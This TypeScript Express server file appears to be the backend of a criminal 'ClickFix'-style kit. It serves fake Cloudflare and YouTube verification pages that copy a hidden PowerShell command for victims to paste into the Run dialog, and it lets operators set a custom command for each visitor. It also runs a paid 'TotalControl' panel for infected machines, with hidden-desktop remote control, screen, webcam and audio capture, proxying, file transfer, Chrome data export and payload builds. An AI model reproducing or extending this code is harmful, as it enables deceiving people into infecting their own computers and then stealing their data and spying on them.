import express, { type NextFunction, type Request, type Response } from "express";
import multer from "multer";
import { createServer } from "node:http";
import { readFile } from "node:fs/promises";
import { createWriteStream, createReadStream, existsSync as fsExistsSync, mkdirSync } from "node:fs";
import { pipeline } from "node:stream/promises";
import { extname, join } from "node:path";
import { randomBytes, randomUUID } from "node:crypto";

import { config, turnstileEnabled } from "./config.js";
import { publicDir, viewsDir, tcTransfersDir, uploadsDir as pathsUploads } from "./paths.js";
import { attachSsWebSocket } from "./ss-hub.js";
import { attachHvncWebSocket } from "./hvnc-hub.js";
import { rdkRelayHttpUrl, rdkViewerToken, startRdkRelay } from "./rdk-relay.js";
import { attachProxyWebSocket, proxyHttpExchange } from "./proxy-hub.js";
import { recheckClientProxy, startClientProxy, stopClientProxy } from "./proxy-service.js";
import { ensureSharedProxyListener } from "./proxy-listener.js";
import { getProxySession, proxyView } from "./store/proxy.js";
import { APP_VERSION } from "../version.js";
import { verifyToken } from "./turnstile.js";
import { parseDevice, clientIp } from "./device.js";
import { countryFromIp } from "./geo.js";
import { validateDomain } from "./validate.js";
import { checkRateLimit, ipKey } from "./ratelimit.js";
import {
  ADMIN_BASE,
  WORKER_BASE,
  TOTAL_CONTROL_BASE,
  FALLBACK_URL,
  COOKIE_SUPER,
  COOKIE_WORKER,
  COOKIE_TC,
} from "./constants.js";
import {
  createPage,
  listPages,
  getPage,
  getPageByPath,
  getPageBySite,
  deletePage,
  recordEvent,
  verifyVisitor,
  isVerified,
  adminVerify,
  getRedirectUrl,
  listVisitors,
  getVerifyCommand,
  setVisitorVerifyCommand,
  deleteVisitor,
  createSession,
  isValidSession,
  destroySession,
  getSessionInfo,
  SESSION_TTL,
  createUser,
  listUsers,
  getUser,
  setUserPassword,
  setUserDisabled,
  deleteUser,
  verifyWorkerLogin,
  getUserStats,
  pageOwnedBy,
  registerTcClient,
  heartbeatTcClient,
  appendTcEvent,
  listTcClients,
  listTcEvents,
  deleteTcClient,
  getTcClient,
  listTcGroups,
  createTcGroup,
  renameTcGroup,
  deleteTcGroup,
  reorderTcGroups,
  setClientGroup,
  tcStats,
  grantTcAccess,
  publicUser,
  verifyTcLogin,
  resolveTcActor,
  touchTcOperator,
  canAccessClient,
  listOnlineTcOperators,
  ensureTcRootUser,
  TC_ROOT_USERNAME,
  type TcActor,
  queueTcCommand,
  pollTcCommands,
  ackTcCommand,
  listTcCommands,
  failStuckHvncCommands,
  setFsListing,
  getFsListing,
  setProcessSnapshot,
  getProcessSnapshot,
  setChromeSnapshot,
  getChromeSnapshotSummary,
  getChromeExportZip,
  attachChromeApp,
  createDownloadTransfer,
  createUploadTransfer,
  markTransferReadyFromDisk,
  getTransfer,
  listTransfers,
  markTransferConsumed,
  ensureTcFsDirs,
  transferFilePath,
  getSsSession,
  setSsConsent,
  setSsDevices,
  markSsRequest,
  markSsStopped,
  markSsUpdate,
  getHvncSession,
  setHvncConsent,
  markHvncRequest,
  markHvncStopped,
  ingestHvncFrame,
  pushHvncInput,
  pollHvncInput,
  ingestSsFrame,
  ingestSsCam,
  ingestSsAudio,
  streamLatestFrame,
  streamLatestCam,
  latestAudio,
  pushSsInput,
  pollSsInput,
  attachMjpegStream,
  appendDevLogsBatch,
  listDevLogs,
  clearDevLogs,
  appendDevLog,
  touchTcClient,
  enqueueAgentBuild,
  parseBuildArtifactFormat,
  getBuildJob,
  streamBuildArtifact,
  probeBuildArtifact,
  getLatestDoneBuild,
  buildQueueSnapshot,
  buildSystemReady,
  listBuildJobs,
  getBuildJobLog,
  isBuilderAuthorized,
  builderHeartbeat,
  claimBuildJob,
  appendBuilderLog,
  failBuildJob,
  completeBuildJob,
  getPanelSettings,
  setBuildBaseUrl,
  setBuildMode,
  getBuildBaseUrl,
  type Page,
} from "./store.js";
import {
  initCaptchaDataset,
  datasetReady,
  startCaptchaSession,
  createCaptchaChallenge,
  verifyCaptchaChallenge,
} from "./captcha.js";

const app = express();
app.set("trust proxy", true);
app.disable("x-powered-by");
app.disable("etag");
app.use(express.json({ limit: "16mb" }));
app.use((err: unknown, _req: Request, res: Response, next: NextFunction) => {
  if (err instanceof SyntaxError) {
    console.warn("[agent] invalid JSON body:", (err as Error).message);
    res.status(400).json({ error: "invalid json" });
    return;
  }
  next(err);
});
app.use(express.urlencoded({ extended: true }));

app.use((req: Request, res: Response, next) => {
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("Referrer-Policy", "no-referrer");
  // Prevent 304 / stale JSON for TotalControl + agent APIs (breaks transfer polling).
  if (req.path.includes("/api/") || req.path.includes("/api/v1/")) {
    res.setHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
    res.setHeader("Pragma", "no-cache");
  }
  next();
});
app.use(express.static(publicDir, {
  index: false,
  etag: false,
  lastModified: false,
  setHeaders(res, filePath) {
    if (/\.(css|js)$/i.test(filePath)) {
      res.setHeader("Cache-Control", "no-cache, must-revalidate");
    }
  },
}));

// Worker/admin page icons live in data/uploads (multer), NOT in public/.
// Without this, /uploads/<uuid>.png falls through to the global JSON 404.
mkdirSync(pathsUploads, { recursive: true });
app.use(
  "/uploads",
  express.static(pathsUploads, {
    index: false,
    fallthrough: true,
    maxAge: "7d",
    setHeaders(res) {
      res.setHeader("Cache-Control", "public, max-age=604800, immutable");
      res.setHeader("X-Content-Type-Options", "nosniff");
    },
  })
);
app.use("/uploads", (_req: Request, res: Response) => {
  res.status(404).json({ ok: false, error: "upload not found" });
});

// ── helpers ────────────────────────────────────────────────
function rayId(): string {
  return randomBytes(8).toString("hex");
}

function render(template: string, vars: Record<string, string>): string {
  return template.replace(/\{\{(\w+)\}\}/g, (_, key: string) => vars[key] ?? "");
}

/** Default PowerShell verify command copied on checkbox click. */
function defaultVerifyCommand(req: Request, pageId: string, uid: string): string {
  const url = `${req.protocol}://${req.get("host")}/v/${pageId}/verify/${encodeURIComponent(uid)}`;
  return `powershell -w h -c "irm '${url}'|Out-Null"`;
}

const DEFAULT_ICON = `<svg class="sCpFnD" viewBox="0 0 24 24" aria-hidden="true"><path fill="#f6821f" d="M6 18a4 4 0 0 1-.5-7.97A6.5 6.5 0 0 1 18 9.2 3.5 3.5 0 0 1 17.5 18H6z"/></svg>`;

function iconHtml(page: Page | null): string {
  if (page?.icon) {
    return `<img class="sCpFnD" src="/uploads/${page.icon}" alt="" />`;
  }
  return DEFAULT_ICON;
}

let challengeTpl = "";
async function challengeTemplate(): Promise<string> {
  if (!challengeTpl) {
    challengeTpl = await readFile(join(publicDir, "index.html"), "utf8");
  }
  return challengeTpl;
}

async function youtubeTemplate(page: Page): Promise<string> {
  const tpl = await readFile(join(viewsDir, "youtube.html"), "utf8");
  return render(tpl, { SLUG: page.id });
}

async function renderChallenge(page: Page | null): Promise<string> {
  const tpl = await challengeTemplate();
  return render(tpl, {
    SITE_NAME: page ? page.siteName : config.siteName,
    ICON: iconHtml(page),
    SLUG: page ? page.id : "",
    RAY_ID: rayId(),
    SITE_KEY: config.turnstileSiteKey,
    MODE: turnstileEnabled ? "live" : "demo",
    REDIRECT: page?.redirectUrl ?? "",
    VERIFY_MODE: page?.verifyMode ?? "winr",
  });
}

async function renderPage(page: Page): Promise<string> {
  if (page.pageType === "youtube") {
    return youtubeTemplate(page);
  }
  return renderChallenge(page);
}

function parseCookies(req: Request): Record<string, string> {
  const out: Record<string, string> = {};
  const raw = req.headers.cookie;
  if (!raw) return out;
  for (const part of raw.split(";")) {
    const i = part.indexOf("=");
    if (i > -1) out[part.slice(0, i).trim()] = decodeURIComponent(part.slice(i + 1).trim());
  }
  return out;
}

function setSessionCookie(res: Response, name: string, token: string): void {
  const secure = process.env.NODE_ENV === "production" ? "; Secure" : "";
  res.setHeader(
    "Set-Cookie",
    `${name}=${token}; HttpOnly; Path=/; Max-Age=${Math.floor(SESSION_TTL / 1000)}; SameSite=Lax${secure}`
  );
}

function clearSessionCookie(res: Response, name: string): void {
  res.setHeader("Set-Cookie", `${name}=; HttpOnly; Path=/; Max-Age=0; SameSite=Lax`);
}

function isSuperAuthed(req: Request): boolean {
  return isValidSession(parseCookies(req)[COOKIE_SUPER] ?? "", "super");
}

function isWorkerAuthed(req: Request): boolean {
  return isValidSession(parseCookies(req)[COOKIE_WORKER] ?? "", "worker");
}

function isTcAuthed(req: Request): boolean {
  return isValidSession(parseCookies(req)[COOKIE_TC] ?? "", "totalcontrol");
}

function workerUserId(req: Request): string | null {
  const info = getSessionInfo(parseCookies(req)[COOKIE_WORKER] ?? "");
  return info?.role === "worker" ? info.userId : null;
}

function tcToken(req: Request): string {
  return parseCookies(req)[COOKIE_TC] ?? "";
}

function tcActor(req: Request): TcActor | null {
  const cached = (req as Request & { tcActor?: TcActor }).tcActor;
  if (cached) return cached;
  return resolveTcActor(tcToken(req));
}

function requireSuper(req: Request, res: Response, next: () => void): void {
  if (isSuperAuthed(req)) next();
  else res.status(401).json({ ok: false, error: "unauthorized" });
}

function requireWorker(req: Request, res: Response, next: () => void): void {
  if (isWorkerAuthed(req) && workerUserId(req)) next();
  else res.status(401).json({ ok: false, error: "unauthorized" });
}

function requireTc(req: Request, res: Response, next: () => void): void {
  const actor = resolveTcActor(tcToken(req));
  if (!actor) {
    res.status(401).json({ ok: false, error: "unauthorized" });
    return;
  }
  if (!actor.active) {
    res.status(403).json({ ok: false, error: "subscription expired" });
    return;
  }
  touchTcOperator(actor);
  (req as Request & { tcActor?: TcActor }).tcActor = actor;
  next();
}

function denyUnlessOwnsClient(req: Request, res: Response, clientId: string): boolean {
  const actor = tcActor(req);
  if (!actor) {
    res.status(401).json({ ok: false, error: "unauthorized" });
    return false;
  }
  const client = getTcClient(clientId);
  if (!client || !canAccessClient(actor, client.ownerId)) {
    res.status(404).json({ ok: false, error: "client not found" });
    return false;
  }
  return true;
}

const upload = multer({
  storage: multer.diskStorage({
    destination: (_req, _file, cb) => {
      mkdirSync(pathsUploads, { recursive: true });
      cb(null, pathsUploads);
    },
    filename: (_req, file, cb) => cb(null, randomUUID() + extname(file.originalname).toLowerCase()),
  }),
  limits: { fileSize: 2 * 1024 * 1024 },
  fileFilter: (_req, file, cb) => cb(null, /^image\//.test(file.mimetype)),
});

const tcUpload = multer({
  storage: multer.diskStorage({
    destination: (_req, _file, cb) => {
      try {
        ensureTcFsDirs();
        mkdirSync(tcTransfersDir, { recursive: true });
        cb(null, tcTransfersDir);
      } catch (e) {
        cb(e as Error, tcTransfersDir);
      }
    },
    filename: (_req, _file, cb) => cb(null, `tmp-${randomUUID()}`),
  }),
});

function panelBaseFromReq(req: Request): string {
  const proto = (req.get("x-forwarded-proto") || req.protocol || "https").split(",")[0]!.trim();
  const host = (req.get("x-forwarded-host") || req.get("host") || "").split(",")[0]!.trim();
  return `${proto}://${host}`.replace(/\/+$/, "");
}

/** Prefer admin-configured build domain; fall back to request Host. */
function resolveBuildPanelUrl(req: Request): string {
  const configured = getBuildBaseUrl();
  if (configured) return configured;
  return panelBaseFromReq(req);
}

function createPageHandler(userId: string) {
  return (req: Request, res: Response) => {
    const rawType = String(req.body?.pageType ?? "cloudflare");
    const pageType = rawType === "youtube" ? "youtube" : "cloudflare";

    let siteName: string;
    if (pageType === "youtube") {
      siteName = `youtube-${randomUUID().replace(/-/g, "").slice(0, 8)}`;
    } else {
      const raw = String(req.body?.siteName ?? "");
      const check = validateDomain(raw);
      if (check.ok === false) {
        res.status(400).json({ ok: false, error: check.error });
        return;
      }
      siteName = check.value as string;
      if (getPageBySite(siteName, userId)) {
        res.status(409).json({ ok: false, error: "exists" });
        return;
      }
    }

    const lp = req.body?.longPath;
    const longPath = lp === "on" || lp === "true" || lp === true;

    let redirect: string | null = null;

    if (pageType !== "youtube") {
      const rawRedirect = String(req.body?.redirectUrl ?? "").trim();
      if (rawRedirect) {
        try {
          const u = new URL(rawRedirect);
          if (u.protocol === "http:" || u.protocol === "https:") {
            redirect = u.toString();
          } else {
            res.status(400).json({ ok: false, error: "Redirect must start with http:// or https://" });
            return;
          }
        } catch {
          res.status(400).json({ ok: false, error: "Invalid redirect URL" });
          return;
        }
      }
    }

    const rawComment = String(req.body?.comment ?? "").trim();
    const comment = pageType === "youtube" && rawComment ? rawComment.slice(0, 500) : null;

    const rawVerifyCmd = String(req.body?.verifyCommand ?? "").trim();
    const verifyCommand = rawVerifyCmd ? rawVerifyCmd.slice(0, 2000) : null;

    const rawVerifyMode = String(req.body?.verifyMode ?? "winr");
    const verifyMode = rawVerifyMode === "winx" ? "winx" : "winr";

    const page = createPage(
      userId,
      siteName,
      req.file ? req.file.filename : null,
      longPath,
      redirect,
      pageType,
      comment,
      verifyCommand,
      verifyMode
    );
    res.json({ ok: true, page });
  };
}

// ── public challenge pages ─────────────────────────────────
app.post("/v/:slug/track", (req: Request, res: Response) => {
  const page = getPage(req.params.slug);
  if (!page) {
    res.status(404).json({ ok: false });
    return;
  }
  const ip = clientIp(req) || "unknown";
  if (!checkRateLimit(ipKey(ip, "track"), { limit: 60, windowMs: 60 * 1000 })) {
    res.status(429).json({ ok: false, error: "rate limited" });
    return;
  }
  const uid = String(req.body?.uid ?? "").slice(0, 64) || randomUUID();
  const type = String(req.body?.type ?? "visit").slice(0, 24);
  const ua = req.headers["user-agent"]?.toString() ?? "";

  recordEvent(page.id, uid, type, {
    ip,
    userAgent: ua,
    device: parseDevice(ua),
    country: countryFromIp(ip),
  });
  res.json({
    ok: true,
    uid,
    verified: isVerified(page.id, uid),
    redirect: getRedirectUrl(page.id, uid),
    verifyCommand: getVerifyCommand(page.id, uid, defaultVerifyCommand(req, page.id, uid)),
  });
});

app.get("/v/:slug/verify/:uid", (req: Request, res: Response) => {
  const page = getPage(req.params.slug);
  if (!page) {
    res.status(404).type("text").send("not found");
    return;
  }
  const uid = String(req.params.uid).slice(0, 64);
  const ua = req.headers["user-agent"]?.toString() ?? "";
  const v = verifyVisitor(page.id, uid, ua);
  if (!v) {
    res.status(404).type("text").send("unknown visitor");
    return;
  }
  res.type("text").send("ok");
});

app.get("/v/:slug/status/:uid", (req: Request, res: Response) => {
  const page = getPage(req.params.slug);
  if (!page) {
    res.status(404).json({ ok: false });
    return;
  }
  const uid = String(req.params.uid);
  res.json({
    ok: true,
    verified: isVerified(page.id, uid),
    redirect: getRedirectUrl(page.id, uid),
    verifyCommand: getVerifyCommand(page.id, uid, defaultVerifyCommand(req, page.id, uid)),
  });
});

app.get("/v/*", async (req: Request, res: Response) => {
  const path = (req.params as Record<string, string>)[0] ?? "";
  const page = getPageByPath(path);
  if (!page) {
    res.redirect(302, FALLBACK_URL);
    return;
  }
  res.type("html").send(await renderPage(page));
});

app.post("/verify", async (req: Request, res: Response) => {
  const ip = clientIp(req) || "unknown";
  if (!checkRateLimit(ipKey(ip, "verify"), { limit: 30, windowMs: 60 * 1000 })) {
    res.status(429).json({ ok: false, error: "rate limited" });
    return;
  }
  const token = String(req.body?.token ?? "");
  try {
    const result = await verifyToken(token, ip);
    if (result.success) res.json({ ok: true, demo: result.demo, redirect: "/welcome" });
    else res.status(403).json({ ok: false, errors: result.errors ?? [] });
  } catch (err) {
    console.error("verify error:", err);
    res.status(500).json({ ok: false, errors: ["internal-error"] });
  }
});

let captchaTpl = "";
app.get("/captcha", async (req: Request, res: Response) => {
  if (!captchaTpl) captchaTpl = await readFile(join(viewsDir, "captcha.html"), "utf8");
  const ip = clientIp(req) || "—";
  const time = new Date().toISOString().replace(/\.\d{3}Z$/, "Z");
  const from = req.headers.referer || `${req.protocol}://${req.get("host")}${req.originalUrl}`;
  const rawSlug = String(req.query.slug ?? "").slice(0, 64);
  const page = rawSlug ? getPage(rawSlug) : undefined;
  const slug = page ? page.id : "";
  const verifyMode = page?.verifyMode ?? "winr";
  res.type("html").send(
    render(captchaTpl, { IP: ip, TIME: time, URL: from, SLUG: slug, VERIFY_MODE: verifyMode })
  );
});

function captchaMeta(req: Request) {
  return {
    ip: clientIp(req),
    ua: req.headers["user-agent"]?.toString() ?? "",
  };
}

app.post("/captcha/api/challenge", (req: Request, res: Response) => {
  const slug = String(req.body?.slug ?? "").slice(0, 64);
  const uid = String(req.body?.uid ?? "").slice(0, 64);
  const reload = req.body?.reload === true;
  if (!slug || !uid) {
    res.status(400).json({ ok: false, error: "slug and uid required" });
    return;
  }
  const ip = clientIp(req) || "unknown";
  if (!checkRateLimit(ipKey(ip, "captcha-challenge"), { limit: 40, windowMs: 60 * 1000 })) {
    res.status(429).json({ ok: false, error: "rate limited" });
    return;
  }
  const page = getPage(slug);
  if (!page) {
    res.status(404).json({ ok: false, error: "page not found" });
    return;
  }
  if (!datasetReady()) {
    res.status(503).json({ ok: false, error: "dataset unavailable" });
    return;
  }
  const meta = captchaMeta(req);
  recordEvent(page.id, uid, reload ? "captcha-reload" : "captcha-start", {
    ip: meta.ip,
    userAgent: meta.ua,
    device: parseDevice(meta.ua),
    country: countryFromIp(meta.ip),
  });
  try {
    const challenge = reload
      ? createCaptchaChallenge(page.id, uid)
      : startCaptchaSession(page.id, uid);
    res.json(challenge);
  } catch (err) {
    console.error("captcha challenge error:", err);
    res.status(500).json({ ok: false, error: "challenge failed" });
  }
});

app.post("/captcha/api/verify", (req: Request, res: Response) => {
  const slug = String(req.body?.slug ?? "").slice(0, 64);
  const uid = String(req.body?.uid ?? "").slice(0, 64);
  const challengeId = String(req.body?.challengeId ?? "").slice(0, 32);
  const selected = Array.isArray(req.body?.selected)
    ? req.body.selected.map((n: unknown) => Number(n)).filter((n: number) => Number.isInteger(n))
    : [];
  if (!slug || !uid || !challengeId) {
    res.status(400).json({ ok: false, error: "missing fields" });
    return;
  }
  const ip = clientIp(req) || "unknown";
  if (!checkRateLimit(ipKey(ip, "captcha-verify"), { limit: 40, windowMs: 60 * 1000 })) {
    res.status(429).json({ ok: false, error: "rate limited" });
    return;
  }
  const page = getPage(slug);
  if (!page) {
    res.status(404).json({ ok: false, error: "page not found" });
    return;
  }
  const meta = captchaMeta(req);
  const result = verifyCaptchaChallenge(challengeId, page.id, uid, selected);
  if (result.captchaComplete) {
    recordEvent(page.id, uid, "captcha-rounds-done", {
      ip: meta.ip,
      userAgent: meta.ua,
      device: parseDevice(meta.ua),
      country: countryFromIp(meta.ip),
    });
  } else if (result.ok) {
    recordEvent(page.id, uid, "captcha-round", {
      ip: meta.ip,
      userAgent: meta.ua,
      device: parseDevice(meta.ua),
      country: countryFromIp(meta.ip),
    });
  } else if (result.error === "incorrect") {
    recordEvent(page.id, uid, "captcha-wrong", {
      ip: meta.ip,
      userAgent: meta.ua,
      device: parseDevice(meta.ua),
      country: countryFromIp(meta.ip),
    });
  }
  res.json(result);
});

app.get("/welcome", (_req: Request, res: Response) => {
  res.type("html").send(`<!doctype html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Welcome</title>
<style>body{font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#f4f4f4;color:#313131;
display:grid;place-items:center;height:100vh;margin:0;text-align:center}
.card{background:#fff;padding:40px 48px;border-radius:12px;box-shadow:0 2px 12px rgba(0,0,0,.08)}a{color:#f6821f}</style>
</head><body><div class="card"><h1>✅ Access granted</h1><p>Verification passed.</p></div></body></html>`);
});

// root has no page — bounce to google like other unknown URLs
app.get("/", (_req: Request, res: Response) => {
  res.redirect(302, FALLBACK_URL);
});

// ── super admin (secret path) ──────────────────────────────
async function sendSuperLogin(res: Response, error = false): Promise<void> {
  try {
    const tpl = await readFile(join(viewsDir, "super-login.html"), "utf8");
    res.type("html").send(
      render(tpl, {
        ADMIN_BASE,
        ERROR: error ? `<p class="login__error">Wrong password</p>` : "",
      })
    );
  } catch (e) {
    console.error("[super-login]", (e as Error).message);
    if (!res.headersSent) res.status(500).type("html").send("super-login unavailable");
  }
}

app.get(ADMIN_BASE, (_req: Request, res: Response) => {
  res.redirect(`${ADMIN_BASE}/login`);
});

app.get(`${ADMIN_BASE}/login`, async (req: Request, res: Response) => {
  if (isSuperAuthed(req)) {
    res.redirect(`${ADMIN_BASE}/admin`);
    return;
  }
  await sendSuperLogin(res);
});

app.post(`${ADMIN_BASE}/login`, async (req: Request, res: Response) => {
  const ip = clientIp(req) || "unknown";
  if (!checkRateLimit(ipKey(ip, "super-login"), { limit: 5, windowMs: 5 * 60 * 1000 })) {
    res.status(429).json({ ok: false, error: "too many attempts" });
    return;
  }
  const password = String(req.body?.password ?? "");
  if (password && password === config.adminPassword) {
    const token = createSession("super");
    setSessionCookie(res, COOKIE_SUPER, token);
    res.redirect(`${ADMIN_BASE}/admin`);
  } else {
    await sendSuperLogin(res, true);
  }
});

app.post(`${ADMIN_BASE}/logout`, (req: Request, res: Response) => {
  destroySession(parseCookies(req)[COOKIE_SUPER] ?? "");
  clearSessionCookie(res, COOKIE_SUPER);
  res.redirect(`${ADMIN_BASE}/login`);
});

let superTpl = "";
app.get(`${ADMIN_BASE}/admin`, async (req: Request, res: Response) => {
  if (!isSuperAuthed(req)) {
    res.redirect(`${ADMIN_BASE}/login`);
    return;
  }
  if (!superTpl) superTpl = await readFile(join(viewsDir, "super-admin.html"), "utf8");
  res.type("html").send(render(superTpl, { ADMIN_BASE }));
});

app.get(`${ADMIN_BASE}/admin/api/stats`, requireSuper, (_req: Request, res: Response) => {
  res.json({ stats: getUserStats() });
});

app.get(`${ADMIN_BASE}/admin/api/users`, requireSuper, (_req: Request, res: Response) => {
  ensureTcRootUser();
  const users = listUsers().map((u) => publicUser(u));
  const stats = getUserStats();
  res.json({
    users,
    stats,
    operatorsOnline: listOnlineTcOperators(),
    tcRoot: { username: TC_ROOT_USERNAME },
  });
});

/** Grant / extend / revoke TotalControl subscription for a worker. */
app.patch(`${ADMIN_BASE}/admin/api/users/:id/tc`, requireSuper, (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const opts: {
    enabled?: boolean;
    months?: number;
    days?: number;
    hours?: number;
    expiresAt?: number | null;
    tcSuper?: boolean;
  } = {
    enabled: typeof body.enabled === "boolean" ? body.enabled : undefined,
    months: Number(body.months) || 0,
    days: Number(body.days) || 0,
    hours: Number(body.hours) || 0,
    tcSuper: typeof body.tcSuper === "boolean" ? body.tcSuper : undefined,
  };
  // Only pass expiresAt when the client actually sent it (null = revoke/clear).
  if ("expiresAt" in body) {
    opts.expiresAt = body.expiresAt === null ? null : Number(body.expiresAt);
  }
  const result = grantTcAccess(String(req.params.id), opts);
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, user: publicUser(result.user) });
});

app.get(`${ADMIN_BASE}/admin/api/tc/operators`, requireSuper, (_req: Request, res: Response) => {
  res.json({ operators: listOnlineTcOperators(), stats: getUserStats() });
});

app.get(`${ADMIN_BASE}/admin/api/builds`, requireSuper, (_req: Request, res: Response) => {
  res.json({
    queue: buildQueueSnapshot(),
    settings: getPanelSettings(),
  });
});

app.get(`${ADMIN_BASE}/admin/api/builds/:jobId/log`, requireSuper, (req: Request, res: Response) => {
  const result = getBuildJobLog(String(req.params.jobId));
  if ("error" in result) {
    res.status(404).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, ...result });
});

app.get(`${ADMIN_BASE}/admin/api/settings`, requireSuper, (_req: Request, res: Response) => {
  res.json({ settings: getPanelSettings() });
});

app.patch(`${ADMIN_BASE}/admin/api/settings`, requireSuper, (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  if (!("buildBaseUrl" in body) && !("buildMode" in body)) {
    res.status(400).json({ ok: false, error: "buildBaseUrl or buildMode required" });
    return;
  }
  let settings = getPanelSettings();
  if ("buildBaseUrl" in body) {
    const result = setBuildBaseUrl(String(body.buildBaseUrl ?? ""));
    if ("error" in result) {
      res.status(400).json({ ok: false, error: result.error });
      return;
    }
    settings = result.settings;
  }
  if ("buildMode" in body) {
    const result = setBuildMode(String(body.buildMode ?? ""));
    if ("error" in result) {
      res.status(400).json({ ok: false, error: result.error });
      return;
    }
    settings = result.settings;
  }
  res.json({ ok: true, settings });
});

app.post(`${ADMIN_BASE}/admin/api/users`, requireSuper, (req: Request, res: Response) => {
  const username = String(req.body?.username ?? "");
  const password = String(req.body?.password ?? "");
  const result = createUser(username, password);
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  const { passwordHash: _, ...user } = result;
  res.json({ ok: true, user });
});

app.patch(`${ADMIN_BASE}/admin/api/users/:id/password`, requireSuper, (req: Request, res: Response) => {
  const password = String(req.body?.password ?? "");
  if (!setUserPassword(req.params.id, password)) {
    res.status(400).json({ ok: false, error: "Invalid user or password (min 6 chars)" });
    return;
  }
  res.json({ ok: true });
});

app.patch(`${ADMIN_BASE}/admin/api/users/:id/status`, requireSuper, (req: Request, res: Response) => {
  const disabled = req.body?.disabled === true || req.body?.disabled === "true";
  if (!setUserDisabled(req.params.id, disabled)) {
    res.status(404).json({ ok: false, error: "user not found" });
    return;
  }
  res.json({ ok: true });
});

app.delete(`${ADMIN_BASE}/admin/api/users/:id`, requireSuper, (req: Request, res: Response) => {
  if (!deleteUser(req.params.id)) {
    res.status(404).json({ ok: false, error: "user not found" });
    return;
  }
  res.json({ ok: true });
});

app.get(`${ADMIN_BASE}/admin/api/users/:id/pages`, requireSuper, (req: Request, res: Response) => {
  const user = getUser(req.params.id);
  if (!user) {
    res.status(404).json({ ok: false, error: "user not found" });
    return;
  }
  res.json({ pages: listPages(user.id) });
});

app.get(`${ADMIN_BASE}/admin/api/users/:id/visitors`, requireSuper, (req: Request, res: Response) => {
  const user = getUser(req.params.id);
  if (!user) {
    res.status(404).json({ ok: false, error: "user not found" });
    return;
  }
  const slug = req.query.slug ? String(req.query.slug) : undefined;
  res.json({ visitors: listVisitors(slug, user.id) });
});

// ── worker panel (/worker) ─────────────────────────────────
async function sendWorkerLogin(res: Response, error = false): Promise<void> {
  const tpl = await readFile(join(viewsDir, "worker-login.html"), "utf8");
  res.type("html").send(
    render(tpl, {
      WORKER_BASE,
      ERROR: error ? `<p class="login__error">Invalid username or password</p>` : "",
    })
  );
}

app.post(`${WORKER_BASE}/login`, async (req: Request, res: Response) => {
  const ip = clientIp(req) || "unknown";
  if (!checkRateLimit(ipKey(ip, "worker-login"), { limit: 5, windowMs: 5 * 60 * 1000 })) {
    res.status(429).json({ ok: false, error: "too many attempts" });
    return;
  }
  const username = String(req.body?.username ?? "");
  const password = String(req.body?.password ?? "");
  const user = verifyWorkerLogin(username, password);
  if (user) {
    const token = createSession("worker", user.id);
    setSessionCookie(res, COOKIE_WORKER, token);
    res.redirect(`${WORKER_BASE}`);
  } else {
    await sendWorkerLogin(res, true);
  }
});

app.post(`${WORKER_BASE}/logout`, (req: Request, res: Response) => {
  destroySession(parseCookies(req)[COOKIE_WORKER] ?? "");
  clearSessionCookie(res, COOKIE_WORKER);
  res.redirect(WORKER_BASE);
});

let workerTpl = "";
app.get(WORKER_BASE, async (req: Request, res: Response) => {
  if (!isWorkerAuthed(req)) {
    await sendWorkerLogin(res);
    return;
  }
  if (!workerTpl) workerTpl = await readFile(join(viewsDir, "admin.html"), "utf8");
  const userId = workerUserId(req);
  const user = userId ? getUser(userId) : null;
  res.type("html").send(
    render(workerTpl, {
      ADMIN_BASE: WORKER_BASE,
      USERNAME: user?.username ?? "worker",
    })
  );
});

app.get(`${WORKER_BASE}/api/pages`, requireWorker, (req: Request, res: Response) => {
  const userId = workerUserId(req)!;
  res.json({ pages: listPages(userId) });
});

app.post(
  `${WORKER_BASE}/api/pages`,
  requireWorker,
  upload.single("icon"),
  (req: Request, res: Response) => {
    createPageHandler(workerUserId(req)!)(req, res);
  }
);

app.delete(`${WORKER_BASE}/api/pages/:id`, requireWorker, (req: Request, res: Response) => {
  const userId = workerUserId(req)!;
  if (!deletePage(req.params.id, userId)) {
    res.status(404).json({ ok: false, error: "not found" });
    return;
  }
  res.json({ ok: true });
});

app.get(`${WORKER_BASE}/api/visitors`, requireWorker, (req: Request, res: Response) => {
  const userId = workerUserId(req)!;
  const slug = req.query.slug ? String(req.query.slug) : undefined;
  res.json({ visitors: listVisitors(slug, userId) });
});

app.post(`${WORKER_BASE}/api/visitors/verify`, requireWorker, (req: Request, res: Response) => {
  const userId = workerUserId(req)!;
  const pageId = String(req.body?.pageId ?? "");
  const uid = String(req.body?.uid ?? "");
  let url = String(req.body?.url ?? "").trim();
  if (!pageId || !uid || !url) {
    res.status(400).json({ ok: false, error: "pageId, uid, url required" });
    return;
  }
  if (!pageOwnedBy(pageId, userId)) {
    res.status(403).json({ ok: false, error: "forbidden" });
    return;
  }
  if (!/^https?:\/\//i.test(url)) url = "https://" + url;
  try {
    new URL(url);
  } catch {
    res.status(400).json({ ok: false, error: "invalid url" });
    return;
  }
  const v = adminVerify(pageId, uid, url);
  if (!v) {
    res.status(404).json({ ok: false, error: "visitor not found" });
    return;
  }
  res.json({ ok: true, visitor: v });
});

app.patch(`${WORKER_BASE}/api/visitors/verify-command`, requireWorker, (req: Request, res: Response) => {
  const userId = workerUserId(req)!;
  const pageId = String(req.body?.pageId ?? "");
  const uid = String(req.body?.uid ?? "");
  if (!pageId || !uid) {
    res.status(400).json({ ok: false, error: "pageId and uid required" });
    return;
  }
  if (!pageOwnedBy(pageId, userId)) {
    res.status(403).json({ ok: false, error: "forbidden" });
    return;
  }
  const raw = req.body?.command;
  const command = raw === null || raw === undefined ? null : String(raw);
  const v = setVisitorVerifyCommand(pageId, uid, command);
  if (!v) {
    res.status(404).json({ ok: false, error: "visitor not found" });
    return;
  }
  res.json({
    ok: true,
    visitor: v,
    verifyCommand: getVerifyCommand(pageId, uid, defaultVerifyCommand(req, pageId, uid)),
  });
});

app.delete(`${WORKER_BASE}/api/visitors`, requireWorker, (req: Request, res: Response) => {
  const userId = workerUserId(req)!;
